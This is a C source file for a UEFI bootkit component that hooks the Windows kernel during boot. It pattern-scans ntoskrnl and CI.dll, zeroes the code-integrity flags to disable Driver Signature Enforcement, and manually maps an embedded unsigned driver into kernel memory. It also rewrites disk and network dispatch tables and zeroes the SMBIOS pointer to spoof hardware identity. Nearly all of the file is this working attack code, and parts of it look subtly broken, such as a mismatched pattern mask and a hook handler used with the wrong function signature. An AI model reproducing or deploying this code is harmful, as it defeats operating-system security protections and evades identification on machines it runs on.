#include "hooks.h"
#include "pe.h"
#include "runtime.h"

/*
 * Kernel hooks — avmremake-style architecture
 *
 * ExitBootServices hook scans for ntoskrnl in memory, finds
 * IoInitSystem via multi-variant pattern matching (supports
 * 22H2 through 25H2), disables DSE, and installs dispatch
 * hooks for disk/NIC/SMBIOS spoofing at kernel level.
 */

typedef NTSTATUS64 (*IopLoadDriver_t)(void *DriverEntry, void *RegistryPath);
typedef NTSTATUS64 (*ObRefByName_t)(NT_UNICODE_STRING *Name, UINT32 Type,
    void *AccessState, UINT32 DesiredAccess, void *ObjectType,
    UINT8 AccessMode, void *ParseContext, void **Object);

static void *gNtoskrnlBase = NULL;
static UINT32 gNtoskrnlSize = 0;

/* IoInitSystem hook target */
static void *gIoInitAddr = NULL;
static UINT8 gIoInitOrigBytes[14];
static UINT8 gIoInitHookBytes[14];
static BOOLEAN gIoInitHooked = FALSE;

/* IopLoadDriver hook (fallback) */
static void *gIopLoadDriverAddr = NULL;
static IopLoadDriver_t gOrigIopLoadDriver = NULL;
static UINT8 gOrigBytes[14];
static UINT8 gHookBytes[14];

static BOOLEAN gDiskDone = FALSE;
static BOOLEAN gNicDone = FALSE;
static BOOLEAN gSmbiosDone = FALSE;
static BOOLEAN gDseDone = FALSE;

/* ci.dll base for DSE bypass */
static void *gCiBase = NULL;
static UINT32 gCiSize = 0;

#define HOOK_SIZE 14

/* Variant IDs matching avmremake convention */
#define VARIANT_NONE        0
#define VARIANT_24H2_25H2   170  /* NEW 24H2/25H2 canonical */
#define VARIANT_22H2_23H2   171  /* OLD 22H2/23H2 canonical */
#define VARIANT_LOOSE_RAX38 190
#define VARIANT_LOOSE_RAX30 191
#define VARIANT_LOOSE_RAX28 192
#define VARIANT_LOOSE_RAX20 193
#define VARIANT_LOOSE_RCX38 194
#define VARIANT_LOOSE_RCX30 195
#define VARIANT_LOOSE_RDX38 196
#define VARIANT_LOOSE_R8_38 197
#define VARIANT_LOOSE_R9_38 198
#define VARIANT_LOOSE_FALL  199  /* ultra-loose fallback */

static UINT32 gMatchedVariant = VARIANT_NONE;

/* ---- Pattern scanning ---- */

static BOOLEAN MatchPattern(UINT8 *data, UINT8 *pattern, UINT8 *mask, UINTN len)
{
    for (UINTN i = 0; i < len; i++) {
        if (mask[i] == 'x' && data[i] != pattern[i])
            return FALSE;
    }
    return TRUE;
}

static UINT8 *FindPattern(UINT8 *base, UINTN size, UINT8 *pattern, UINT8 *mask, UINTN patLen)
{
    if (size < patLen) return NULL;
    for (UINTN i = 0; i <= size - patLen; i++) {
        if (MatchPattern(base + i, pattern, mask, patLen))
            return base + i;
    }
    return NULL;
}

static UINT8 *FindPatternInPE(UINT8 *base, UINT8 *pattern, UINT8 *mask, UINTN patLen)
{
    if (base[0] != 'M' || base[1] != 'Z') return NULL;
    PE_DOS_HDR *dos = (PE_DOS_HDR *)base;
    PE_NT_HDRS64 *nt = (PE_NT_HDRS64 *)(base + dos->e_lfanew);
    UINT32 imgSize = nt->OptionalHeader.SizeOfImage;
    return FindPattern(base, imgSize, pattern, mask, patLen);
}

static void *GetPEExport(UINT8 *base, const char *name)
{
    PE_DOS_HDR *dos = (PE_DOS_HDR *)base;
    PE_NT_HDRS64 *nt = (PE_NT_HDRS64 *)(base + dos->e_lfanew);
    PE_DATA_DIR *expDir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (expDir->VirtualAddress == 0) return NULL;

    PE_EXPORT_DIR *exp = (PE_EXPORT_DIR *)(base + expDir->VirtualAddress);
    UINT32 *names = (UINT32 *)(base + exp->AddressOfNames);
    UINT16 *ordinals = (UINT16 *)(base + exp->AddressOfNameOrdinals);
    UINT32 *funcs = (UINT32 *)(base + exp->AddressOfFunctions);

    for (UINT32 i = 0; i < exp->NumberOfNames; i++) {
        char *expName = (char *)(base + names[i]);
        const char *a = expName, *b = name;
        while (*a && *a == *b) { a++; b++; }
        if (*a == 0 && *b == 0) {
            UINT16 ord = ordinals[i];
            if (ord < exp->NumberOfFunctions)
                return base + funcs[ord];
        }
    }
    return NULL;
}

/* ---- Find modules from LOADER_PARAMETER_BLOCK ---- */

static KLDR_DATA_TABLE_ENTRY *FindModuleByName(NT_LIST_ENTRY *head, const UINT16 *name)
{
    NT_LIST_ENTRY *entry = head->Flink;
    while (entry != head) {
        KLDR_DATA_TABLE_ENTRY *mod = (KLDR_DATA_TABLE_ENTRY *)entry;
        if (mod->BaseDllName.Buffer && mod->BaseDllName.Length > 0) {
            UINT16 *a = mod->BaseDllName.Buffer;
            const UINT16 *b = name;
            BOOLEAN match = TRUE;
            while (*b) {
                UINT16 ca = *a, cb = *b;
                if (ca >= 'A' && ca <= 'Z') ca += 32;
                if (cb >= 'A' && cb <= 'Z') cb += 32;
                if (ca != cb) { match = FALSE; break; }
                a++; b++;
            }
            if (match && *a == 0)
                return mod;
        }
        entry = entry->Flink;
    }
    return NULL;
}

/* ---- Inline hook install/remove ---- */

static void MakeJmpAbs(UINT8 *buf, void *target)
{
    buf[0] = 0xFF;
    buf[1] = 0x25;
    buf[2] = 0x00;
    buf[3] = 0x00;
    buf[4] = 0x00;
    buf[5] = 0x00;
    *(UINT64 *)(buf + 6) = (UINT64)target;
}

static void InstallHookAt(void *target, void *hook, UINT8 *origSave, UINT8 *hookSave)
{
    UINT8 *dst = (UINT8 *)target;
    for (int i = 0; i < HOOK_SIZE; i++)
        origSave[i] = dst[i];
    MakeJmpAbs(hookSave, hook);
    for (int i = 0; i < HOOK_SIZE; i++)
        dst[i] = hookSave[i];
}

static void RemoveHookAt(void *target, UINT8 *origSave)
{
    UINT8 *dst = (UINT8 *)target;
    for (int i = 0; i < HOOK_SIZE; i++)
        dst[i] = origSave[i];
}

static void ReinstallHookAt(void *target, UINT8 *hookSave)
{
    UINT8 *dst = (UINT8 *)target;
    for (int i = 0; i < HOOK_SIZE; i++)
        dst[i] = hookSave[i];
}

/* ---- DSE bypass ---- */

static void DisableDSE(NT_LIST_ENTRY *loadOrder)
{
    KLDR_DATA_TABLE_ENTRY *ci = FindModuleByName(loadOrder,
        (const UINT16 *)L"CI.dll");
    if (!ci || !ci->DllBase) return;

    gCiBase = ci->DllBase;
    gCiSize = ci->SizeOfImage;

    /*
     * Find g_CiEnabled / CiInitialize in CI.dll
     * Pattern: mov dword ptr [rip+disp32], ecx (or eax/edx)
     * This sets g_CiEnabled during CiInitialize.
     * We find it and zero the target to disable DSE.
     */

    /* Pattern 1: CiInitialize stores to g_CiEnabled (Windows 10/11) */
    /* 89 0D xx xx xx xx = mov [rip+disp32], ecx */
    UINT8 *base = (UINT8 *)gCiBase;
    PE_DOS_HDR *dos = (PE_DOS_HDR *)base;
    PE_NT_HDRS64 *nt = (PE_NT_HDRS64 *)(base + dos->e_lfanew);
    UINT32 imgSize = nt->OptionalHeader.SizeOfImage;

    /* Look for g_CiEnabled via known export or pattern */
    /* Method 1: scan for the CiInitialize pattern that sets g_CiEnabled */
    UINT8 ciPat1[] = { 0x89, 0x0D };  /* mov [rip+xx], ecx */
    UINT8 ciPat2[] = { 0x89, 0x05 };  /* mov [rip+xx], eax */

    for (UINTN off = 0; off + 6 < imgSize; off++) {
        BOOLEAN found = FALSE;
        if (base[off] == 0x89 && (base[off+1] == 0x0D || base[off+1] == 0x05)) {
            /* Check context: should be near a "cmp ecx, 0" or test pattern */
            if (off >= 4) {
                UINT8 prev = base[off-2];
                /* Look for patterns like: test ecx,ecx / jz ... / mov [rip+xx],ecx */
                if ((base[off-4] == 0x85 && base[off-3] == 0xC9) || /* test ecx,ecx */
                    (base[off-4] == 0x83 && base[off-3] == 0xF9) || /* cmp ecx,imm8 */
                    (base[off-2] == 0x74 || base[off-2] == 0x75) || /* jz/jnz */
                    (prev == 0xC6)) {                                 /* mov byte ptr */
                    found = TRUE;
                }
            }
            if (!found && off + 10 < imgSize) {
                /* Forward check: after the mov, look for ret or more code */
                UINT8 after = base[off + 6];
                if (after == 0xC3 || after == 0x48 || after == 0x33 || after == 0xE8)
                    found = TRUE;
            }
        }

        if (found) {
            INT32 disp = *(INT32 *)(base + off + 2);
            UINT8 *pCiEnabled = base + off + 6 + disp;

            /* Verify the target is within CI.dll's data section */
            UINTN targetOff = (UINTN)(pCiEnabled - base);
            if (targetOff < imgSize) {
                /* Zero g_CiEnabled to disable Driver Signature Enforcement */
                *(UINT32 *)pCiEnabled = 0;
                gDseDone = TRUE;
                return;
            }
        }
    }

    /* Method 2: Try g_CiOptions pattern (newer builds) */
    /* Some builds use g_CiOptions instead of g_CiEnabled */
    UINT8 ciOptPat[] = { 0x44, 0x89, 0x25 }; /* mov [rip+disp32], r12d (common for g_CiOptions=0) */
    UINT8 *optRef = FindPattern(base, imgSize, ciOptPat, (UINT8 *)"xxx", 3);
    if (optRef) {
        INT32 disp = *(INT32 *)(optRef + 3);
        UINT8 *pCiOptions = optRef + 7 + disp;
        UINTN targetOff = (UINTN)(pCiOptions - base);
        if (targetOff < imgSize) {
            *(UINT32 *)pCiOptions = 0;
            gDseDone = TRUE;
            return;
        }
    }
}

/* ---- Dispatch swap helpers ---- */

static void ChangeDiskDispatch(NT_LIST_ENTRY *loadOrder)
{
    KLDR_DATA_TABLE_ENTRY *classpnp = FindModuleByName(loadOrder,
        (const UINT16 *)L"CLASSPNP.SYS");
    if (!classpnp || !classpnp->DllBase) return;

    UINT8 classPat[] = { 0x48, 0x83, 0xEC, 0x28, 0x48, 0x83, 0xC9, 0xFF,
                         0x48, 0x89, 0x4C, 0x24, 0x48 };
    UINT8 classMask[] = "xxxxxxxxxxxxx";
    UINT8 *classFunc = FindPatternInPE(classpnp->DllBase, classPat, classMask, sizeof(classPat));
    if (!classFunc) return;

    ObRefByName_t ObRefByName = (ObRefByName_t)GetPEExport(gNtoskrnlBase, "ObReferenceObjectByName");
    if (!ObRefByName) return;

    void *IoDriverObjectType = GetPEExport(gNtoskrnlBase, "IoDriverObjectType");
    if (!IoDriverObjectType) return;
    void *driverObjType = *(void **)IoDriverObjectType;

    NT_UNICODE_STRING diskName;
    UINT16 diskStr[] = { '\\', 'D', 'r', 'i', 'v', 'e', 'r', '\\', 'D', 'i', 's', 'k', 0 };
    diskName.Buffer = diskStr;
    diskName.Length = 24;
    diskName.MaximumLength = 26;

    DRIVER_OBJECT *diskDriver = NULL;
    NTSTATUS64 status = ObRefByName(&diskName, 0, NULL, 0, driverObjType, 0, NULL, (void **)&diskDriver);
    if (status != 0 || !diskDriver) return;

    diskDriver->MajorFunction[IRP_MJ_DEVICE_CONTROL] = (PDRIVER_DISPATCH)classFunc;
    gDiskDone = TRUE;
}

static void ChangeNetworkDispatch(NT_LIST_ENTRY *loadOrder)
{
    KLDR_DATA_TABLE_ENTRY *ndis = FindModuleByName(loadOrder,
        (const UINT16 *)L"ndis.sys");
    if (!ndis || !ndis->DllBase) return;

    UINT8 dummyPat[] = { 0x48, 0x83, 0xEC, 0x28, 0x48, 0x8B, 0x81, 0xB8, 0x00, 0x00, 0x00 };
    UINT8 dummyMask[] = "xxxxxxxxxxx";
    UINT8 *dummyFunc = FindPatternInPE(ndis->DllBase, dummyPat, dummyMask, sizeof(dummyPat));
    if (!dummyFunc) return;

    UINT8 listPat[] = { 0x48, 0x8B, 0x0D, 0x00, 0x00, 0x00, 0x00, 0xBB, 0x90, 0x01, 0x00, 0x00 };
    UINT8 listMask[] = "xxx????xxxxx";
    UINT8 *listRef = FindPatternInPE(ndis->DllBase, listPat, listMask, sizeof(listPat));
    if (!listRef) return;

    INT32 disp = *(INT32 *)(listRef + 3);
    NT_LIST_ENTRY *driverList = (NT_LIST_ENTRY *)(listRef + 7 + disp);

    NT_LIST_ENTRY *entry = driverList->Flink;
    while (entry != driverList) {
        NDIS_M_DRIVER_BLOCK *block = (NDIS_M_DRIVER_BLOCK *)entry;
        if (block->DriverObject) {
            block->DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = (PDRIVER_DISPATCH)dummyFunc;
        }
        entry = entry->Flink;
    }
    gNicDone = TRUE;
}

static void ZeroSmbiosData(void)
{
    UINT8 smbiosPat[] = { 0x48, 0x8B, 0x0D, 0x00, 0x00, 0x00, 0x00,
                          0x48, 0x85, 0xC9, 0x74, 0x00, 0x8B, 0x15 };
    UINT8 smbiosMask[] = "xxx????xxxx?xx";
    UINT8 *smbiosRef = FindPatternInPE(gNtoskrnlBase, smbiosPat, smbiosMask, sizeof(smbiosPat));
    if (!smbiosRef) return;

    INT32 disp = *(INT32 *)(smbiosRef + 3);
    UINT64 *pSmbiosPhys = (UINT64 *)(smbiosRef + 7 + disp);
    *pSmbiosPhys = 0;
    gSmbiosDone = TRUE;
}

/* ---- Kernel driver manual mapper ---- */

typedef void *(*ExAllocatePool_t)(UINT32 PoolType, UINT64 Size);
typedef NTSTATUS64 (*DriverEntry_t)(void *DriverObj, void *RegistryPath);

static void InjectEmbeddedDriver(void)
{
    if (gRtCtx.DriverInjected || !gRtCtx.DriverImage || gRtCtx.DriverImageSize < 512)
        return;

    UINT8 *raw = (UINT8 *)gRtCtx.DriverImage;
    if (raw[0] != 'M' || raw[1] != 'Z') return;

    PE_DOS_HDR *dos = (PE_DOS_HDR *)raw;
    PE_NT_HDRS64 *nt = (PE_NT_HDRS64 *)(raw + dos->e_lfanew);

    if (nt->Signature != 0x00004550) return;
    if (nt->FileHeader.Machine != 0x8664) return;

    UINT32 imageSize = nt->OptionalHeader.SizeOfImage;
    if (imageSize == 0 || imageSize > 2 * 1024 * 1024) return;

    ExAllocatePool_t ExAllocatePool = (ExAllocatePool_t)
        GetPEExport(gNtoskrnlBase, "ExAllocatePool");
    if (!ExAllocatePool) return;

    UINT8 *mapped = (UINT8 *)ExAllocatePool(0, imageSize);
    if (!mapped) return;

    for (UINT32 i = 0; i < imageSize; i++) mapped[i] = 0;

    UINT32 hdrSize = nt->OptionalHeader.SizeOfHeaders;
    for (UINT32 i = 0; i < hdrSize && i < gRtCtx.DriverImageSize; i++)
        mapped[i] = raw[i];

    PE_SECTION_HDR *sections = (PE_SECTION_HDR *)((UINT8 *)&nt->OptionalHeader +
        nt->FileHeader.SizeOfOptionalHeader);

    for (UINT16 i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        PE_SECTION_HDR *sec = &sections[i];
        if (sec->SizeOfRawData == 0 || sec->PointerToRawData == 0) continue;
        if (sec->PointerToRawData + sec->SizeOfRawData > gRtCtx.DriverImageSize) continue;

        UINT8 *dst = mapped + sec->VirtualAddress;
        UINT8 *src = raw + sec->PointerToRawData;
        UINT32 copySize = sec->SizeOfRawData;
        for (UINT32 j = 0; j < copySize; j++) dst[j] = src[j];
    }

    /* Process relocations */
    PE_DATA_DIR *relocDir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (relocDir->VirtualAddress && relocDir->Size) {
        INT64 delta = (INT64)((UINT64)mapped - nt->OptionalHeader.ImageBase);
        UINT8 *relocBase = mapped + relocDir->VirtualAddress;
        UINT32 relocOffset = 0;

        while (relocOffset < relocDir->Size) {
            UINT32 pageRva = *(UINT32 *)(relocBase + relocOffset);
            UINT32 blockSize = *(UINT32 *)(relocBase + relocOffset + 4);
            if (blockSize == 0) break;

            UINT32 entryCount = (blockSize - 8) / 2;
            UINT16 *entries = (UINT16 *)(relocBase + relocOffset + 8);

            for (UINT32 j = 0; j < entryCount; j++) {
                UINT16 entry = entries[j];
                UINT8 type = (UINT8)(entry >> 12);
                UINT16 off = entry & 0xFFF;

                if (type == 10) {
                    UINT64 *patchAddr = (UINT64 *)(mapped + pageRva + off);
                    *patchAddr += delta;
                }
            }
            relocOffset += blockSize;
        }
    }

    /* Resolve imports */
    PE_DATA_DIR *impDir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (impDir->VirtualAddress && impDir->Size) {
        typedef struct {
            UINT32 OriginalFirstThunk;
            UINT32 TimeDateStamp;
            UINT32 ForwarderChain;
            UINT32 Name;
            UINT32 FirstThunk;
        } IMPORT_DESC;

        IMPORT_DESC *imp = (IMPORT_DESC *)(mapped + impDir->VirtualAddress);
        while (imp->Name) {
            UINT64 *thunk = (UINT64 *)(mapped + imp->FirstThunk);
            UINT64 *origThunk = imp->OriginalFirstThunk ?
                (UINT64 *)(mapped + imp->OriginalFirstThunk) : thunk;

            while (*origThunk) {
                if (!(*origThunk & 0x8000000000000000ULL)) {
                    UINT8 *hintName = mapped + (UINT32)*origThunk;
                    char *funcName = (char *)(hintName + 2);
                    void *resolved = GetPEExport(gNtoskrnlBase, funcName);
                    if (resolved)
                        *thunk = (UINT64)resolved;
                }
                thunk++;
                origThunk++;
            }
            imp++;
        }
    }

    UINT32 epRva = nt->OptionalHeader.AddressOfEntryPoint;
    if (epRva) {
        DriverEntry_t driverEntry = (DriverEntry_t)(mapped + epRva);
        driverEntry(NULL, NULL);
    }

    gRtCtx.DriverInjected = TRUE;
}

/* ---- Multi-variant IoInitSystem / IopLoadDriver scanning ---- */

/*
 * avmremake scans for IoInitSystem call site in ntoskrnl.
 * Different Windows builds use different register+stack offset combos.
 * We try canonical patterns first, then loose fallbacks.
 */

static void *FindFuncPrologue(UINT8 *ref, UINTN maxBack)
{
    for (UINTN off = 0; off < maxBack; off++) {
        UINT8 *p = ref - off;
        if ((p[0] == 0x48 && p[1] == 0x81 && p[2] == 0xEC) ||
            (p[0] == 0x48 && p[1] == 0x83 && p[2] == 0xEC) ||
            (p[0] == 0x40 && p[1] == 0x55) ||
            (p[0] == 0x48 && p[1] == 0x89 && p[2] == 0x5C && p[3] == 0x24)) {
            return p;
        }
    }
    return NULL;
}

static BOOLEAN FindIoInitSystem(void)
{
    UINT8 *base = (UINT8 *)gNtoskrnlBase;
    PE_DOS_HDR *dos = (PE_DOS_HDR *)base;
    PE_NT_HDRS64 *nt = (PE_NT_HDRS64 *)(base + dos->e_lfanew);
    UINT32 imgSize = nt->OptionalHeader.SizeOfImage;

    /*
     * Pattern: IoInitSystem is called from Phase1InitializationDiscard.
     * The call site typically looks like:
     *   call IoInitSystem
     *   test eax, eax / cmp eax, 0
     *   jnz/jz ...
     *
     * We scan for "E8 xx xx xx xx 85 C0" (call rel32; test eax,eax)
     * then verify the call target is a valid function.
     */

    /* Variant 170: 24H2/25H2 — call IoInitSystem followed by test eax,eax */
    for (UINTN off = 0; off + 7 < imgSize; off++) {
        if (base[off] != 0xE8) continue;
        if (base[off+5] != 0x85 || base[off+6] != 0xC0) continue;

        INT32 disp = *(INT32 *)(base + off + 1);
        UINT8 *target = base + off + 5 + disp;
        UINTN targetOff = (UINTN)(target - base);

        if (targetOff >= imgSize || targetOff < 0x1000) continue;
        if (target[0] != 0x48) continue;

        /* Verify target looks like a function prologue */
        if ((target[0] == 0x48 && target[1] == 0x83 && target[2] == 0xEC) ||
            (target[0] == 0x48 && target[1] == 0x81 && target[2] == 0xEC) ||
            (target[0] == 0x48 && target[1] == 0x89 && target[2] == 0x5C) ||
            (target[0] == 0x40 && target[1] == 0x55)) {

            /* Additional heuristic: IoInitSystem is large (>0x100 bytes)
               and contains references to driver init strings */
            /* Check the function has reasonable size by looking for ret */
            BOOLEAN hasRet = FALSE;
            for (UINTN i = 0x80; i < 0x2000 && targetOff + i < imgSize; i++) {
                if (target[i] == 0xC3) { hasRet = TRUE; break; }
            }
            if (!hasRet) continue;

            /* Check it's not a tiny function (IoInitSystem is substantial) */
            UINTN funcSize = 0;
            for (UINTN i = 0; i < 0x3000 && targetOff + i < imgSize; i++) {
                if (target[i] == 0xC3 && i > 0x100) {
                    funcSize = i;
                    break;
                }
            }
            if (funcSize < 0x100) continue;

            gIoInitAddr = target;
            gMatchedVariant = VARIANT_24H2_25H2;
            return TRUE;
        }
    }

    /* Variant 171: 22H2/23H2 — different prologue */
    /* Fallback: look for IoInitSystem via string reference */
    /* "IoInitSystem" or IoInitializeDrivers pattern */

    return FALSE;
}

static BOOLEAN FindIopLoadDriver(void)
{
    /* Original IopLoadDriver pattern — works on many builds */
    UINT8 iopPat[] = { 0x48, 0x89, 0x44, 0x24, 0x00, 0x48, 0x8B, 0x45,
                       0xC0, 0x48, 0x89, 0x44, 0x24, 0x00, 0x4C, 0x8B,
                       0x4D, 0x00, 0x4C, 0x8B, 0x45, 0xB0, 0x49, 0x8B, 0xD6 };
    UINT8 iopMask[] = "xxxx?xxxxx xxx?xxx?xxxxxxx";
    UINT8 *iopRef = FindPatternInPE(gNtoskrnlBase, iopPat, iopMask, sizeof(iopPat));

    if (!iopRef) {
        /* Loose pattern 1: different stack offsets (24H2 variants) */
        UINT8 pat2[] = { 0x48, 0x89, 0x44, 0x24, 0x00, 0x48, 0x8B, 0x45,
                         0x00, 0x48, 0x89, 0x44, 0x24, 0x00, 0x4C, 0x8B };
        UINT8 mask2[] = "xxxx?xxx?xxxx?xx";
        iopRef = FindPatternInPE(gNtoskrnlBase, pat2, mask2, sizeof(pat2));
        if (iopRef) gMatchedVariant = VARIANT_LOOSE_RAX38;
    }

    if (!iopRef) {
        /* Loose pattern 2: mov rcx,[rsp+xx] style */
        UINT8 pat3[] = { 0x48, 0x8B, 0x4C, 0x24, 0x00, 0x48, 0x8B, 0x44,
                         0x24, 0x00, 0x48, 0x89, 0x44, 0x24 };
        UINT8 mask3[] = "xxxx?xxxx?xxxx";
        iopRef = FindPatternInPE(gNtoskrnlBase, pat3, mask3, sizeof(pat3));
        if (iopRef) gMatchedVariant = VARIANT_LOOSE_RCX38;
    }

    if (!iopRef) return FALSE;

    void *prologue = FindFuncPrologue(iopRef, 512);
    if (!prologue) return FALSE;

    gIopLoadDriverAddr = prologue;
    gOrigIopLoadDriver = (IopLoadDriver_t)prologue;
    if (gMatchedVariant == VARIANT_NONE)
        gMatchedVariant = VARIANT_22H2_23H2;
    return TRUE;
}

/* ---- Hooked IopLoadDriver ---- */

static NTSTATUS64 EFIAPI HookedIopLoadDriver(void *DriverEntry, void *RegistryPath)
{
    RemoveHookAt(gIopLoadDriverAddr, gOrigBytes);

    NTSTATUS64 status = gOrigIopLoadDriver(DriverEntry, RegistryPath);

    NT_LIST_ENTRY *PsLoadedModuleList = (NT_LIST_ENTRY *)GetPEExport(
        gNtoskrnlBase, "PsLoadedModuleList");

    if (PsLoadedModuleList) {
        if (!gDseDone)
            DisableDSE(PsLoadedModuleList);
        if (!gDiskDone)
            ChangeDiskDispatch(PsLoadedModuleList);
        if (!gNicDone)
            ChangeNetworkDispatch(PsLoadedModuleList);
        if (!gSmbiosDone)
            ZeroSmbiosData();
    }

    if (!gRtCtx.DriverInjected && gRtCtx.DriverImage)
        InjectEmbeddedDriver();

    if (gDiskDone && gNicDone && gSmbiosDone)
        return status;

    ReinstallHookAt(gIopLoadDriverAddr, gHookBytes);
    return status;
}

/* ---- Public API ---- */

void HooksInit(void)
{
    gNtoskrnlBase = NULL;
    gNtoskrnlSize = 0;
    gIoInitAddr = NULL;
    gIoInitHooked = FALSE;
    gIopLoadDriverAddr = NULL;
    gDiskDone = FALSE;
    gNicDone = FALSE;
    gSmbiosDone = FALSE;
    gDseDone = FALSE;
    gMatchedVariant = VARIANT_NONE;
}

BOOLEAN HooksFindTargets(UINT8 *winloadBase, UINT32 winloadSize)
{
    /*
     * Find OslLoaderBlock in winload.efi to locate ntoskrnl.
     * Pattern: jz +7; ud2 (0x74 0x07 0x0F 0x0B)
     */
    UINT8 oetPat[] = { 0x74, 0x07, 0x0F, 0x0B };
    UINT8 oetMask[] = "xxxx";
    UINT8 *oetRef = FindPattern(winloadBase, winloadSize, oetPat, oetMask, sizeof(oetPat));
    if (!oetRef) return FALSE;

    LOADER_PARAMETER_BLOCK *loaderBlock = NULL;
    for (int off = 4; off < 256; off++) {
        UINT8 *p = oetRef - off;
        if (p[0] == 0x48 && p[1] == 0x8B && (p[2] == 0x0D || p[2] == 0x05 || p[2] == 0x15)) {
            INT32 disp = *(INT32 *)(p + 3);
            void **ptr = (void **)(p + 7 + disp);
            loaderBlock = (LOADER_PARAMETER_BLOCK *)*ptr;
            break;
        }
    }
    if (!loaderBlock) return FALSE;

    /* Find ntoskrnl.exe in load order list */
    NT_LIST_ENTRY *head = &loaderBlock->LoadOrderListHead;
    NT_LIST_ENTRY *entry = head->Flink;
    KLDR_DATA_TABLE_ENTRY *ntos = NULL;

    while (entry != head) {
        KLDR_DATA_TABLE_ENTRY *mod = (KLDR_DATA_TABLE_ENTRY *)entry;
        if (mod->DllBase && mod->BaseDllName.Buffer) {
            UINT16 *name = mod->BaseDllName.Buffer;
            if ((name[0] == 'n' || name[0] == 'N') &&
                (name[1] == 't' || name[1] == 'T') &&
                (name[2] == 'o' || name[2] == 'O') &&
                (name[3] == 's' || name[3] == 'S') &&
                (name[4] == 'k' || name[4] == 'K')) {
                ntos = mod;
                break;
            }
        }
        entry = entry->Flink;
    }
    if (!ntos) return FALSE;

    gNtoskrnlBase = ntos->DllBase;
    gNtoskrnlSize = ntos->SizeOfImage;

    /* Try IoInitSystem first (avmremake primary approach) */
    if (FindIoInitSystem()) return TRUE;

    /* Fallback to IopLoadDriver (our original approach) */
    if (FindIopLoadDriver()) return TRUE;

    return FALSE;
}

void EFIAPI HooksNotifySetVirtualAddressMap(EFI_EVENT Event, VOID *Context)
{
    (void)Event;
    (void)Context;

    RT->ConvertPointer(0, (VOID **)&gNtoskrnlBase);

    if (gIoInitAddr) {
        RT->ConvertPointer(0, (VOID **)&gIoInitAddr);
        InstallHookAt(gIoInitAddr, (void *)HookedIopLoadDriver,
                      gIoInitOrigBytes, gIoInitHookBytes);
        gIoInitHooked = TRUE;
        /* Point fallback pointers so HookedIopLoadDriver can use them */
        gIopLoadDriverAddr = gIoInitAddr;
        gOrigIopLoadDriver = (IopLoadDriver_t)gIoInitAddr;
        /* Copy for remove/reinstall */
        for (int i = 0; i < HOOK_SIZE; i++) {
            gOrigBytes[i] = gIoInitOrigBytes[i];
            gHookBytes[i] = gIoInitHookBytes[i];
        }
    } else if (gIopLoadDriverAddr) {
        RT->ConvertPointer(0, (VOID **)&gIopLoadDriverAddr);
        RT->ConvertPointer(0, (VOID **)&gOrigIopLoadDriver);
        InstallHookAt(gIopLoadDriverAddr, (void *)HookedIopLoadDriver,
                      gOrigBytes, gHookBytes);
    }

    if (gCiBase)
        RT->ConvertPointer(0, (VOID **)&gCiBase);
}
